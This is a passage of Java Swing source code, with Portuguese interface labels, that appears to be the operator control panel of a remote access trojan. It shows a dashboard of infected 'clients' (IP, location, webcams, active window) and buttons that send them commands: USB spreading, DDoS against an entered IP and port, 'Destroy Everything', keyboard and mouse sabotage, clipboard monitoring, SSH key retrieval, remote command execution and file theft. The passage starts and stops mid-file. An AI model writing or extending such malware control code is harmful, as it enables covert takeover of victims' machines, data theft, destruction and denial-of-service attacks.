        sysBtns.add(createAccentButton("Listar Antivírus", NEON_CYAN, e -> sendDirectCommand("functions listav")));
        sysBtns.add(createAccentButton("USB Spread", NEON_RED, e -> sendDirectCommand("functions usbspread")));
        sysBtns.add(createAccentButton("Abrir Webpage", NEON, e -> {
            String u = JOptionPane.showInputDialog(getInstance(), "URL:", "Webpage", JOptionPane.PLAIN_MESSAGE);
            if (u != null && !u.isEmpty()) sendDirectCommand("functions webpage " + u);
        }));
        sysCard.add(sysBtns, BorderLayout.CENTER);

        // ===== CHAOS & FUN =====
        JPanel chaosCard = new JPanel(new BorderLayout(0, 8));
        chaosCard.setOpaque(false);
        chaosCard.setBorder(new CompoundBorder(
                new LineBorder(new Color(NEON_YELLOW.getRed(), NEON_YELLOW.getGreen(), NEON_YELLOW.getBlue(), 80), 1, true),
                new EmptyBorder(14, 14, 14, 14)));
        JLabel chaosTitle = new JLabel("[CAOS & DIVERSÃO]");
        chaosTitle.setFont(new Font("Consolas", Font.BOLD, 15));
        chaosTitle.setForeground(NEON_YELLOW);
        JLabel chaosDesc = new JLabel("<html>Stress tests, bugs, rickroll e ações<br>destrutivas. Use com moderação!</html>");
        chaosDesc.setFont(new Font("Consolas", Font.PLAIN, 11));
        chaosDesc.setForeground(TEXT_MUTED);
        JPanel chaosHead = new JPanel(new BorderLayout(0, 4));
        chaosHead.setOpaque(false);
        chaosHead.add(chaosTitle, BorderLayout.NORTH);
        chaosHead.add(chaosDesc, BorderLayout.CENTER);
        chaosCard.add(chaosHead, BorderLayout.NORTH);

        JPanel chaosBtns = new JPanel(new GridLayout(0, 2, 5, 5));
        chaosBtns.setOpaque(false);
        chaosBtns.add(createAccentButton("Stress Test", NEON_YELLOW, e -> sendDirectCommand("functions stress")));
        chaosBtns.add(createAccentButton("Beep Sonoro", NEON_YELLOW, e -> sendDirectCommand("functions beep")));
        chaosBtns.add(createAccentButton("Bug de Mouse", NEON_YELLOW, e -> sendDirectCommand("functions mousebug")));
        chaosBtns.add(createAccentButton("Bug de Teclado", NEON_YELLOW, e -> sendDirectCommand("functions keyboardbug")));
        chaosBtns.add(createAccentButton("Rickroll", NEON_GREEN, e -> sendDirectCommand("functions rickroll")));
        chaosBtns.add(createAccentButton("DDoS", NEON_RED, e -> {
            String d = JOptionPane.showInputDialog(getInstance(), "IP:porta threads:", "DDoS", JOptionPane.PLAIN_MESSAGE);
            if (d != null && !d.isEmpty()) sendDirectCommand("ddos " + d);
        }));
        chaosBtns.add(createAccentButton("Destroy Everything", new Color(255, 50, 50), e -> sendDirectCommand("destroyeverything")));
        chaosBtns.add(createAccentButton("Criar Pastas", NEON_YELLOW, e -> sendDirectCommand("functions mkdirs")));
        chaosBtns.add(createAccentButton("Clipboard Monitor", NEON_CYAN, e -> sendDirectCommand("clipboard monitor")));
        chaosBtns.add(createAccentButton("Clipboard Stop", NEON_YELLOW, e -> sendDirectCommand("clipboard stop")));
        chaosCard.add(chaosBtns, BorderLayout.CENTER);

        mainGrid.add(wrapCardBg(scareCard));
        mainGrid.add(wrapCardBg(prankCard));
        mainGrid.add(wrapCardBg(sysCard));
        mainGrid.add(wrapCardBg(chaosCard));

        JScrollPane functionsScroll = new JScrollPane(mainGrid);
        functionsScroll.setOpaque(false);
        functionsScroll.getViewport().setOpaque(false);
        functionsScroll.setBorder(new EmptyBorder(0, 0, 0, 0));
        functionsScroll.getVerticalScrollBar().setUnitIncrement(20);

        panel.add(functionsScroll, BorderLayout.CENTER);
        return panel;
    }

    // ==================== TOOL CARD BUILDERS ====================

    private JPanel createToolCard(String title, String desc, Color accent, String cmd, String prompt) {
        JPanel card = new JPanel(new BorderLayout(8, 8));
        card.setOpaque(false);
        card.setBorder(new CompoundBorder(
                new LineBorder(new Color(accent.getRed(), accent.getGreen(), accent.getBlue(), 80), 1, true),
                new EmptyBorder(14, 14, 14, 14)
        ));
        card.setBackground(CARD_BG);

        JLabel titleLabel = new JLabel(title);
        titleLabel.setFont(new Font("Consolas", Font.BOLD, 14));
        titleLabel.setForeground(accent);

        JLabel descLabel = new JLabel("<html>" + desc + "</html>");
        descLabel.setFont(new Font("Consolas", Font.PLAIN, 11));
        descLabel.setForeground(TEXT_MUTED);

        JButton btn = createAccentButton("Executar", accent, e -> {
            String userInput = JOptionPane.showInputDialog(getInstance(), prompt, title, JOptionPane.PLAIN_MESSAGE);
            if (userInput != null) {
                sendDirectCommand(cmd + (userInput.trim().isEmpty() ? "" : " " + userInput.trim()));
            }
        });

        JPanel textPanel = new JPanel(new BorderLayout(0, 4));
        textPanel.setOpaque(false);
        textPanel.add(titleLabel, BorderLayout.NORTH);
        textPanel.add(descLabel, BorderLayout.CENTER);

        card.add(textPanel, BorderLayout.CENTER);
        card.add(btn, BorderLayout.SOUTH);

        return wrapCardBg(card);
    }

    private JPanel createToolCardSimple(String title, String desc, Color accent, String cmd) {
        JPanel card = new JPanel(new BorderLayout(8, 8));
        card.setOpaque(false);
        card.setBorder(new CompoundBorder(
                new LineBorder(new Color(accent.getRed(), accent.getGreen(), accent.getBlue(), 80), 1, true),
                new EmptyBorder(14, 14, 14, 14)
        ));

        JLabel titleLabel = new JLabel(title);
        titleLabel.setFont(new Font("Consolas", Font.BOLD, 14));
        titleLabel.setForeground(accent);

        JLabel descLabel = new JLabel("<html>" + desc + "</html>");
        descLabel.setFont(new Font("Consolas", Font.PLAIN, 11));
        descLabel.setForeground(TEXT_MUTED);

        JButton btn = createAccentButton("Executar", accent, e -> sendDirectCommand(cmd));

        JPanel textPanel = new JPanel(new BorderLayout(0, 4));
        textPanel.setOpaque(false);
        textPanel.add(titleLabel, BorderLayout.NORTH);
        textPanel.add(descLabel, BorderLayout.CENTER);

        card.add(textPanel, BorderLayout.CENTER);
        card.add(btn, BorderLayout.SOUTH);

        return wrapCardBg(card);
    }

    private JPanel wrapCardBg(JPanel inner) {
        JPanel wrapper = new JPanel(new BorderLayout()) {
            @Override
            protected void paintComponent(Graphics g) {
                Graphics2D g2 = (Graphics2D) g.create();
                g2.setRenderingHint(RenderingHints.KEY_ANTIALIASING, RenderingHints.VALUE_ANTIALIAS_ON);
                g2.setColor(CARD_BG);
                g2.fillRoundRect(0, 0, getWidth(), getHeight(), 12, 12);
                g2.dispose();
                super.paintComponent(g);
            }
        };
        wrapper.setOpaque(false);
        wrapper.add(inner, BorderLayout.CENTER);
        return wrapper;
    }

    private JPanel createStatCard(String title, JLabel valueLabel, Color accent) {
        JPanel card = new JPanel(new BorderLayout(5, 8)) {
            @Override
            protected void paintComponent(Graphics g) {
                Graphics2D g2 = (Graphics2D) g.create();
                g2.setRenderingHint(RenderingHints.KEY_ANTIALIASING, RenderingHints.VALUE_ANTIALIAS_ON);
                g2.setColor(CARD_BG);
                g2.fillRoundRect(0, 0, getWidth(), getHeight(), 14, 14);
                g2.setColor(new Color(accent.getRed(), accent.getGreen(), accent.getBlue(), 30));
                g2.drawRoundRect(0, 0, getWidth() - 1, getHeight() - 1, 14, 14);
                g2.dispose();
                super.paintComponent(g);
            }
        };
        card.setOpaque(false);
        card.setBorder(new EmptyBorder(16, 16, 16, 16));

        JLabel titleLbl = new JLabel(title, SwingConstants.CENTER);
        titleLbl.setFont(new Font("Consolas", Font.BOLD, 10));
        titleLbl.setForeground(TEXT_MUTED);

        valueLabel.setFont(new Font("Consolas", Font.BOLD, 20));
        valueLabel.setForeground(accent);

        card.add(titleLbl, BorderLayout.NORTH);
        card.add(valueLabel, BorderLayout.CENTER);

        return card;
    }

    private JButton createAccentButton(String text, Color accent, ActionListener action) {
        JButton b = new JButton(text) {
            @Override
            protected void paintComponent(Graphics g) {
                Graphics2D g2 = (Graphics2D) g.create();
                g2.setRenderingHint(RenderingHints.KEY_ANTIALIASING, RenderingHints.VALUE_ANTIALIAS_ON);
                g2.setColor(new Color(accent.getRed(), accent.getGreen(), accent.getBlue(), 25));
                g2.fillRoundRect(0, 0, getWidth(), getHeight(), 10, 10);
                g2.setColor(new Color(accent.getRed(), accent.getGreen(), accent.getBlue(), 100));
                g2.drawRoundRect(0, 0, getWidth() - 1, getHeight() - 1, 10, 10);
                g2.dispose();
                super.paintComponent(g);
            }
        };
        b.setForeground(accent);
        b.setFont(new Font("Consolas", Font.BOLD, 12));
        b.setContentAreaFilled(false);
        b.setFocusPainted(false);
        b.setBorder(new EmptyBorder(8, 16, 8, 16));
        b.setCursor(Cursor.getPredefinedCursor(Cursor.HAND_CURSOR));
        b.addActionListener(action);
        b.addMouseListener(new MouseAdapter() {
            @Override
            public void mouseEntered(MouseEvent e) {
                b.setForeground(accent.brighter());
            }

            @Override
            public void mouseExited(MouseEvent e) {
                b.setForeground(accent);
            }
        });
        return b;
    }

    private JLabel infoLabel(String text) {
        JLabel l = new JLabel(text);
        l.setForeground(TEXT_MUTED);
        l.setFont(new Font("Consolas", Font.PLAIN, 12));
        return l;
    }

    // ==================== SECTIONS (maintained for compatibility) ====================

    private JPanel sectionMisc() {
        JPanel miscPanel = new GridCard("Diversos", 3, 2);
        miscPanel.add(createSimpleActionButton("Info", "info"));
        miscPanel.add(createSimpleActionButton("Ping", "ping"));
        miscPanel.add(createSimpleActionButton("Atualizar", "update"));
        miscPanel.add(createSimpleActionButton("Desconectar", "close"));
        miscPanel.add(createSimpleActionButton("Reiniciar", "restart"));
        miscPanel.add(createSimpleActionButton("Desinstalar", "uninstall"));
        return miscPanel;
    }

    private JPanel sectionCommands() {
        JPanel commandsPanel = new GridCard("Processos", 3, 2);
        commandsPanel.add(createInputActionButton("Executar", "cmd", "Digite o comando a executar:"));
        commandsPanel.add(createInputActionButton("Console / Processo", "console", "ID do processo e comando:", input -> {
            String[] parts = input.trim().split(" ");
            if (parts.length > 0 && parts[0].matches("\\d+")) return "exec";
            return "console";
        }));
        commandsPanel.add(createSimpleActionButton("Listar", "listprocess"));
        commandsPanel.add(createInputActionButton("Matar", "kill", "ID do processo:"));
        commandsPanel.add(createInputActionButton("Logs", "log", "ID do processo:"));
        commandsPanel.add(createSimpleActionButton("Liberar Memória", "gc"));
        return commandsPanel;
    }

    private JPanel sectionMessages() {
        JPanel messagesPanel = new GridCard("Mensagens", 3, 2);
        messagesPanel.add(createInputActionButton("Mensagem", "msg", "Digite a mensagem:", s -> s.endsWith("?") ? "ask" : "msg"));
        messagesPanel.add(createSimpleActionButton("Chat de Texto", "chat <"));
        messagesPanel.add(createSimpleActionButton("Chat de Voz", "audio controls"));
        messagesPanel.add(createInputActionButton("Clipboard", "clipboard", "Definir clipboard (<<< para receber):"));
        messagesPanel.add(createInputActionButton("Reproduzir Voz", "voice", "Texto:"));
        messagesPanel.add(createSimpleActionButton("Funções", "functionspanel"));
        return messagesPanel;
    }

    private JPanel sectionMouseKeyboard() {
        JPanel panel = new GridCard("Mouse e Teclado", 2, 2);
        panel.add(createMouseButton("Clique Esquerdo", "lclick"));
        panel.add(createMouseButton("Clique Direito", "rclick"));
        panel.add(createMouseButton("Clique Meio", "mclick"));
        panel.add(createInputActionButton("Digitar Texto", "type", "Texto:"));
        return panel;
    }

    private JPanel sectionFolders() {
        JPanel folderPanel = new GridCard("Pastas", 3, 2);
        folderPanel.add(createSimpleActionButton("Listar (ls)", "ls"));
        folderPanel.add(createInputActionButton("Entrar (cd)", "cd", "Nome da pasta:"));
        folderPanel.add(createSimpleActionButton("Voltar (cd ..)", "cd .."));
        folderPanel.add(createInputActionButton("Criar Pasta (mkdir)", "mkdir", "Nome da pasta:"));
        folderPanel.add(createSimpleActionButton("Pasta Principal (user.dir)", "cd user.dir"));
        folderPanel.add(createSimpleActionButton("Pasta Usuário (user.home)", "cd user.home"));
        return folderPanel;
    }

    private JPanel sectionFiles() {
        JPanel filePanel = new GridCard("Arquivos", 6, 2);
        filePanel.add(createInputActionButton("Receber (receive)", "receive", "Arquivo/Pasta:"));
        filePanel.add(createInputActionButton("Enviar (send)", "send", "Arquivo/Pasta:"));
        filePanel.add(createInputActionButton("Copiar (copy)", "copy", "Origem-/-Destino:"));
        filePanel.add(createInputActionButton("Mover (move)", "move", "Origem-/-Destino:"));
        filePanel.add(createInputActionButton("Excluir (del)", "del", "Arquivo/Pasta:"));
        filePanel.add(createInputActionButton("Baixar (download)", "download", "URL:"));
        filePanel.add(createInputActionButton("Zipar (zip)", "zip", "Pasta ou arquivo:"));
        filePanel.add(createInputActionButton("Deszipar (unzip)", "unzip", "Arquivo.zip:"));
        filePanel.add(createInputActionButton("Visualizar (view)", "view", "Arquivo:"));
        filePanel.add(createInputActionButton("Detalhes (fileinfo)", "fileinfo", "Arquivo:"));
        filePanel.add(createInputActionButton("Procurar (findfile)", "findfile", "Parte do nome:"));
        filePanel.add(createInputActionButton("Chaves SSH (sshkey)", "sshkey", "getkey/list/Chave:"));
        return filePanel;
    }

    // ==================== CLIENT DASHBOARD ====================

    private JPanel createClientDashboardTab() {
        JPanel panel = new GradientPanel(BG_DARK_1, BG_DARK_2);
        panel.setLayout(new BorderLayout(15, 15));
        panel.setBorder(new EmptyBorder(20, 20, 20, 20));

        JPanel headerRow = new JPanel(new BorderLayout());
        headerRow.setOpaque(false);

        JLabel headerLbl = new JLabel("Painel de Clientes — Visão em tempo real");
        headerLbl.setFont(new Font("Consolas", Font.BOLD, 16));
        headerLbl.setForeground(NEON);

        JLabel subtitleLbl = new JLabel("Atualização automática a cada 3 segundos");
        subtitleLbl.setFont(new Font("Consolas", Font.PLAIN, 11));
        subtitleLbl.setForeground(TEXT_MUTED);

        JPanel headerText = new JPanel();
        headerText.setOpaque(false);
        headerText.setLayout(new BoxLayout(headerText, BoxLayout.Y_AXIS));
        headerText.add(headerLbl);
        headerText.add(subtitleLbl);

        JButton refreshBtn = createAccentButton("Atualizar Agora", NEON_CYAN, e -> refreshClientDashboard());
        headerRow.add(headerText, BorderLayout.WEST);
        headerRow.add(refreshBtn, BorderLayout.EAST);

        clientDashboardGrid = new JPanel(new GridLayout(0, 3, 12, 12));
        clientDashboardGrid.setOpaque(false);

        JScrollPane scroll = new JScrollPane(clientDashboardGrid);
        scroll.setOpaque(false);
        scroll.getViewport().setOpaque(false);
        scroll.setBorder(new EmptyBorder(0, 0, 0, 0));
        scroll.getVerticalScrollBar().setUnitIncrement(20);

        JPanel bottomBar = new JPanel(new FlowLayout(FlowLayout.LEFT, 20, 8));
        bottomBar.setOpaque(false);
        bottomBar.setBorder(new CompoundBorder(
                new MatteBorder(1, 0, 0, 0, BORDER_COLOR),
                new EmptyBorder(8, 10, 8, 10)
        ));
        JLabel bottomInfo = new JLabel("Clique em um cliente para selecionar e executar ações rápidas");
        bottomInfo.setFont(new Font("Consolas", Font.PLAIN, 11));
        bottomInfo.setForeground(TEXT_MUTED);
        bottomBar.add(bottomInfo);

        panel.add(headerRow, BorderLayout.NORTH);
        panel.add(scroll, BorderLayout.CENTER);
        panel.add(bottomBar, BorderLayout.SOUTH);

        clientDashboardTimer = new Timer(3000, e -> refreshClientDashboard());
        clientDashboardTimer.start();

        refreshClientDashboard();

        return panel;
    }

    private void refreshClientDashboard() {
        if (clientDashboardGrid == null) return;
        clientDashboardGrid.removeAll();

        if (ConnectServer.CLIENTS.isEmpty()) {
            JPanel emptyPanel = new JPanel(new BorderLayout());
            emptyPanel.setOpaque(false);
            JLabel emptyIcon = new JLabel("⊘", SwingConstants.CENTER);
            emptyIcon.setFont(new Font("Consolas", Font.PLAIN, 48));
            emptyIcon.setForeground(new Color(NEON.getRed(), NEON.getGreen(), NEON.getBlue(), 60));
            JLabel emptyText = new JLabel("Nenhum cliente conectado", SwingConstants.CENTER);
            emptyText.setFont(new Font("Consolas", Font.BOLD, 16));
            emptyText.setForeground(TEXT_MUTED);
            JLabel emptyHint = new JLabel("Aguardando conexões na porta " + Connect.PORT + "...", SwingConstants.CENTER);
            emptyHint.setFont(new Font("Consolas", Font.PLAIN, 12));
            emptyHint.setForeground(new Color(TEXT_MUTED.getRed(), TEXT_MUTED.getGreen(), TEXT_MUTED.getBlue(), 120));
            JPanel textPanel = new JPanel();
            textPanel.setOpaque(false);
            textPanel.setLayout(new BoxLayout(textPanel, BoxLayout.Y_AXIS));
            emptyIcon.setAlignmentX(Component.CENTER_ALIGNMENT);
            emptyText.setAlignmentX(Component.CENTER_ALIGNMENT);
            emptyHint.setAlignmentX(Component.CENTER_ALIGNMENT);
            textPanel.add(Box.createVerticalGlue());
            textPanel.add(emptyIcon);
            textPanel.add(Box.createVerticalStrut(10));
            textPanel.add(emptyText);
            textPanel.add(Box.createVerticalStrut(5));
            textPanel.add(emptyHint);
            textPanel.add(Box.createVerticalGlue());
            emptyPanel.add(textPanel, BorderLayout.CENTER);
            clientDashboardGrid.setLayout(new BorderLayout());
            clientDashboardGrid.add(emptyPanel, BorderLayout.CENTER);
        } else {
            clientDashboardGrid.setLayout(new GridLayout(0, 3, 12, 12));
            for (ClientHandler handler : new ArrayList<>(ConnectServer.CLIENTS.values())) {
                clientDashboardGrid.add(createClientCard(handler));
            }
        }

        clientDashboardGrid.revalidate();
        clientDashboardGrid.repaint();
    }

    private JPanel createClientCard(final ClientHandler handler) {
        final Color accent = getClientAccent(handler.getClientId());

        JPanel card = new JPanel(new BorderLayout(8, 8)) {
            @Override
            protected void paintComponent(Graphics g) {
                Graphics2D g2 = (Graphics2D) g.create();
                g2.setRenderingHint(RenderingHints.KEY_ANTIALIASING, RenderingHints.VALUE_ANTIALIAS_ON);
                g2.setColor(CARD_BG);
                g2.fillRoundRect(0, 0, getWidth(), getHeight(), 14, 14);
                g2.setColor(new Color(accent.getRed(), accent.getGreen(), accent.getBlue(), 50));
                g2.drawRoundRect(0, 0, getWidth() - 1, getHeight() - 1, 14, 14);
                g2.dispose();
                super.paintComponent(g);
            }
        };
        card.setOpaque(false);
        card.setBorder(new EmptyBorder(14, 14, 14, 14));
        card.setPreferredSize(new Dimension(320, 240));

        // Header: status dot + name + ID
        JPanel headerPanel = new JPanel(new BorderLayout(8, 0));
        headerPanel.setOpaque(false);

        JLabel dot = new JLabel("●");
        boolean connected = handler.getClientSocket() != null
                && handler.getClientSocket().isConnected()
                && !handler.getClientSocket().isClosed();
        dot.setForeground(connected ? NEON_GREEN : NEON_RED);
        dot.setFont(new Font("Consolas", Font.PLAIN, 18));

        JLabel nameLabel = new JLabel("#" + handler.getClientId() + "  " + handler.getClientName());
        nameLabel.setFont(new Font("Consolas", Font.BOLD, 15));
        nameLabel.setForeground(accent);

        headerPanel.add(dot, BorderLayout.WEST);
        headerPanel.add(nameLabel, BorderLayout.CENTER);

        // Info grid
        JPanel info = new JPanel();
        info.setOpaque(false);
        info.setLayout(new BoxLayout(info, BoxLayout.Y_AXIS));
        info.setBorder(new EmptyBorder(6, 0, 6, 0));

        info.add(createClientInfoLine("IP", handler.getClientIP(), TEXT_MUTED));
        info.add(createClientInfoLine("Local", handler.getLocation(), TEXT_MUTED));
        info.add(createClientInfoLine("OS", handler.getOs(), NEON_CYAN));
        info.add(createClientInfoLine("Janela", truncate(handler.getActiveWindow(), 30), TEXT_MUTED));

        long pingVal = handler.getPing();
        Color pingColor = pingVal < 100 ? NEON_GREEN : (pingVal < 500 ? NEON_YELLOW : NEON_RED);
        info.add(createClientInfoLine("Ping", pingVal + "ms", pingColor));

        info.add(createClientInfoLine("Telas", String.valueOf(handler.getScreens()), TEXT_MUTED));
        info.add(createClientInfoLine("Webcams", String.valueOf(handler.getWebcams()), TEXT_MUTED));
        info.add(createClientInfoLine("Instalado", handler.getInstallDate(), TEXT_MUTED));

        // Quick actions
        JPanel actions = new JPanel(new GridLayout(1, 4, 4, 0));
        actions.setOpaque(false);

        final int cid = handler.getClientId();
        actions.add(createAccentButton("Sel", accent, e -> {
            ConnectServer.SELECTED_CLIENT = cid;
            for (int i = 0; i < clientCombo.getItemCount(); i++) {
                if (clientCombo.getItemAt(i).equals(String.valueOf(cid))) {
                    clientCombo.setSelectedIndex(i);
                    break;
                }
            }
            ConnectServer.msg("Cliente #" + cid + " selecionado!");
        }));
        actions.add(createAccentButton("Info", NEON_CYAN, e -> {
            ConnectServer.SELECTED_CLIENT = cid;
            ConnectServer.handleCommand("info");
        }));
        actions.add(createAccentButton("Tela", NEON_PURPLE, e -> {
            ConnectServer.SELECTED_CLIENT = cid;
            ConnectServer.handleCommand("screen");
        }));
        actions.add(createAccentButton("Fechar", NEON_RED, e -> {
            ConnectServer.SELECTED_CLIENT = cid;
            ConnectServer.handleCommand("close");
        }));

        card.add(headerPanel, BorderLayout.NORTH);
        card.add(info, BorderLayout.CENTER);
        card.add(actions, BorderLayout.SOUTH);

        return card;
    }

    private JPanel createClientInfoLine(String label, String value, Color valueColor) {
        JPanel row = new JPanel(new FlowLayout(FlowLayout.LEFT, 4, 1));
        row.setOpaque(false);
        row.setMaximumSize(new Dimension(Integer.MAX_VALUE, 18));

        JLabel lblKey = new JLabel(label + ": ");
        lblKey.setFont(new Font("Consolas", Font.BOLD, 11));
        lblKey.setForeground(new Color(TEXT_MUTED.getRed(), TEXT_MUTED.getGreen(), TEXT_MUTED.getBlue(), 180));

        JLabel lblVal = new JLabel(value);
        lblVal.setFont(new Font("Consolas", Font.PLAIN, 11));
        lblVal.setForeground(valueColor);

        row.add(lblKey);
        row.add(lblVal);
        return row;
    }

    private Color getClientAccent(int id) {
        Color[] accents = {NEON, NEON_GREEN, NEON_CYAN, NEON_PURPLE, NEON_YELLOW};
        return accents[Math.abs(id) % accents.length];
    }

    private String truncate(String text, int maxLen) {
        if (text == null) return "N/A";
        return text.length() > maxLen ? text.substring(0, maxLen) + "..." : text;
    }

    // ==================== STYLE HELPERS ====================

    private void applyDarkNimbus() {
        try {
            UIManager.setLookAndFeel("javax.swing.plaf.nimbus.NimbusLookAndFeel");
            if (DARK_MODE) {
                UIManager.put("control", BG_DARK_1);
                UIManager.put("text", TEXT_MAIN);
                UIManager.put("nimbusBase", new Color(18, 24, 32));
                UIManager.put("nimbusFocus", NEON);
                UIManager.put("nimbusLightBackground", BG_DARK_2);
                UIManager.put("info", BG_DARK_2);
                UIManager.put("nimbusSelectionBackground", new Color(33, 38, 45));
                UIManager.put("nimbusSelectedText", TEXT_MAIN);
                UIManager.put("nimbusDisabledText", new Color(100, 110, 120));
                UIManager.put("OptionPane.background", BG_DARK_2);
                UIManager.put("Panel.background", BG_DARK_1);
                UIManager.put("TabbedPane.background", BG_DARK_1);
                UIManager.put("TabbedPane.foreground", TEXT_MAIN);
                UIManager.put("TextField.background", new Color(22, 27, 34));
                UIManager.put("TextField.foreground", TEXT_MAIN);
                UIManager.put("TextArea.background", new Color(13, 17, 23));
                UIManager.put("TextArea.foreground", TEXT_MAIN);
                UIManager.put("ComboBox.background", new Color(22, 27, 34));
                UIManager.put("ComboBox.foreground", TEXT_MAIN);
                UIManager.put("Button.background", new Color(33, 38, 45));
                UIManager.put("Button.foreground", TEXT_MAIN);
                UIManager.put("Table.background", new Color(13, 17, 23));
                UIManager.put("Table.foreground", TEXT_MAIN);
                UIManager.put("TableHeader.background", BG_DARK_2);
            }
        } catch (Exception ignored) {
        }
        SwingUtilities.updateComponentTreeUI(this);
    }

    private static JLabel label(String t) {
        JLabel l = new JLabel(t);
        l.setForeground(TEXT_MAIN);
        l.setFont(new Font("Consolas", Font.PLAIN, 13));
        return l;
    }

    private static void styleField(JTextField f) {
        f.setBackground(new Color(22, 27, 34));
        f.setForeground(TEXT_MAIN);
        f.setCaretColor(NEON);
        f.setFont(new Font("Consolas", Font.PLAIN, 13));
        f.setBorder(new CompoundBorder(
                new LineBorder(BORDER_COLOR, 1),
                new EmptyBorder(6, 8, 6, 8)
        ));
    }

    private static void styleCombo(JComboBox<?> c) {
        c.setBackground(new Color(22, 27, 34));
        c.setForeground(TEXT_MAIN);
        c.setFont(new Font("Consolas", Font.PLAIN, 13));
        c.setBorder(new LineBorder(BORDER_COLOR, 1));
    }

    private static void styleSpinner(JSpinner s) {
        s.setBackground(new Color(22, 27, 34));
        s.setForeground(TEXT_MAIN);
        s.setFont(new Font("Consolas", Font.PLAIN, 13));
        s.setBorder(new LineBorder(BORDER_COLOR, 1));
        JComponent editor = s.getEditor();
        if (editor instanceof JSpinner.DefaultEditor) {
            JTextField field = ((JSpinner.DefaultEditor) editor).getTextField();
            field.setBackground(new Color(22, 27, 34));
            field.setForeground(TEXT_MAIN);
            field.setCaretColor(NEON);
            field.setFont(new Font("Consolas", Font.PLAIN, 13));
        }
    }

    public static JButton createButton(String text) {
        JButton b = new JButton(text) {
            @Override
            protected void paintComponent(Graphics g) {
                Graphics2D g2 = (Graphics2D) g.create();
                g2.setRenderingHint(RenderingHints.KEY_ANTIALIASING, RenderingHints.VALUE_ANTIALIAS_ON);
                Object state = getClientProperty("TOGGLE_STATE");
                if ("ON".equals(state)) {
                    g2.setPaint(new GradientPaint(0, 0, new Color(35, 80, 50), 0, getHeight(), new Color(20, 50, 30)));
                    g2.fillRoundRect(0, 0, getWidth(), getHeight(), 10, 10);
                    g2.setColor(NEON_GREEN);
                    g2.drawRoundRect(0, 0, getWidth() - 1, getHeight() - 1, 10, 10);
                } else if ("LOADING".equals(state)) {
                    g2.setPaint(new GradientPaint(0, 0, new Color(80, 70, 30), 0, getHeight(), new Color(50, 45, 15)));
                    g2.fillRoundRect(0, 0, getWidth(), getHeight(), 10, 10);
                    g2.setColor(NEON_YELLOW);
                    g2.drawRoundRect(0, 0, getWidth() - 1, getHeight() - 1, 10, 10);
                } else if ("OFF".equals(state)) {
                    g2.setPaint(new GradientPaint(0, 0, new Color(80, 35, 35), 0, getHeight(), new Color(50, 20, 20)));
                    g2.fillRoundRect(0, 0, getWidth(), getHeight(), 10, 10);
                    g2.setColor(NEON_RED);
                    g2.drawRoundRect(0, 0, getWidth() - 1, getHeight() - 1, 10, 10);
                } else {
                    g2.setPaint(new GradientPaint(0, 0, new Color(33, 38, 45), 0, getHeight(), new Color(22, 27, 34)));
                    g2.fillRoundRect(0, 0, getWidth(), getHeight(), 10, 10);
                    g2.setColor(BORDER_COLOR);
                    g2.drawRoundRect(0, 0, getWidth() - 1, getHeight() - 1, 10, 10);
                }
                super.paintComponent(g2);
                g2.dispose();
            }
        };
        b.setForeground(TEXT_MAIN);
        b.setFont(new Font("Consolas", Font.BOLD, 12));
        b.setContentAreaFilled(false);
        b.setFocusPainted(false);
        b.setBorder(new EmptyBorder(8, 12, 8, 12));
        b.setCursor(Cursor.getPredefinedCursor(Cursor.HAND_CURSOR));
        b.addMouseListener(new MouseAdapter() {
            @Override
            public void mouseEntered(MouseEvent e) {
                b.setForeground(NEON);
            }

            @Override
            public void mouseExited(MouseEvent e) {
                Object state = b.getClientProperty("TOGGLE_STATE");
                b.setForeground(state != null ? Color.WHITE : TEXT_MAIN);
            }
        });
        return b;
    }

    // ==================== BUTTON FACTORIES ====================

    public static JButton createSimpleActionButton(String visibleText, String commandToSend) {
        return createSimpleActionButton(visibleText, commandToSend, 12);
    }

    public static JButton createSimpleActionButton(String visibleText, String commandToSend, int font) {
        JButton button = createButton(visibleText);
        button.setFont(new Font("Consolas", Font.BOLD, font));
        if (font <= 12) button.setMargin(new Insets(4, 8, 4, 8));
        button.addActionListener(e -> sendDirectCommand(commandToSend.replace("%fps%", String.valueOf(ServerImageComponents.FPS))));
        return button;
    }

    public static JButton createInputActionButton(String visibleText, String commandPrefix, String promptMessage) {
        return createInputActionButton(visibleText, commandPrefix, promptMessage, null);
    }

    public static JButton createInputActionButton(String visibleText, String commandPrefix, String promptMessage, Function<String, String> function) {
        JButton btn = createButton(visibleText);
        btn.setFont(new Font("Consolas", Font.BOLD, 12));
        btn.setMargin(new Insets(4, 8, 4, 8));
        configInputButton(btn, visibleText, commandPrefix, promptMessage, function);
        return btn;
    }

    public static void configInputButton(JButton button, String visibleText, String commandPrefix, String promptMessage, Function<String, String> function) {
        button.addActionListener(e -> {
            String userInput = JOptionPane.showInputDialog(getInstance(), promptMessage, visibleText, JOptionPane.PLAIN_MESSAGE);
            if (userInput != null && !userInput.trim().isEmpty()) {
                if (function != null) {
                    sendDirectCommand(function.apply(userInput) + " " + userInput);
                } else {
                    sendDirectCommand(commandPrefix + " " + userInput);
                }
            }
            if (commandPrefix.equalsIgnoreCase("voice")) {
                ServerAudioComponents.playText(userInput);
            }
        });
    }

    private JButton createMouseButton(String visibleText, String commandPrefix) {
        JButton btn = createButton(visibleText);
        btn.setFont(new Font("Consolas", Font.BOLD, 12));
        btn.setMargin(new Insets(4, 8, 4, 8));
        btn.addActionListener(e -> {
            String coords = JOptionPane.showInputDialog(this, "Coordenadas (x y):", visibleText, JOptionPane.PLAIN_MESSAGE);
            if (coords != null && !coords.trim().isEmpty()) {
                sendDirectCommand(commandPrefix + " " + coords);
            } else {
                sendDirectCommand(commandPrefix);
            }
        });
        return btn;
    }

    private JButton createActionBtn(String label, String command) {
        JButton b = createButton(label);
        b.addActionListener(e -> ServerGUI.sendDirectCommand(command));
        return b;
    }

    // ==================== ACTIONS ====================

    public static void sendDirectCommand(String command) {
        String selection = (String) clientCombo.getSelectedItem();
        if (selection == null || selection.equals("Nenhum")) {
            ConnectServer.SELECTED_CLIENT = 0;
        } else if (selection.equals("Todos")) {
            ConnectServer.SELECTED_CLIENT = -1;
        } else {
            try {
                ConnectServer.SELECTED_CLIENT = Integer.parseInt(selection);
            } catch (NumberFormatException ex) {
                log("ID inválido: " + selection);
                return;
            }
        }
        ConnectServer.handleCommand(command);
    }

    private void sendCommand() {
        String command = commandField.getText().trim();
        if (command.isEmpty()) return;
        String selection = (String) clientCombo.getSelectedItem();
        if (selection == null || selection.equals("Nenhum")) {
            ConnectServer.SELECTED_CLIENT = 0;
        } else if (selection.equals("Todos")) {
            ConnectServer.SELECTED_CLIENT = -1;
        } else {
            try {
                ConnectServer.SELECTED_CLIENT = Integer.parseInt(selection);
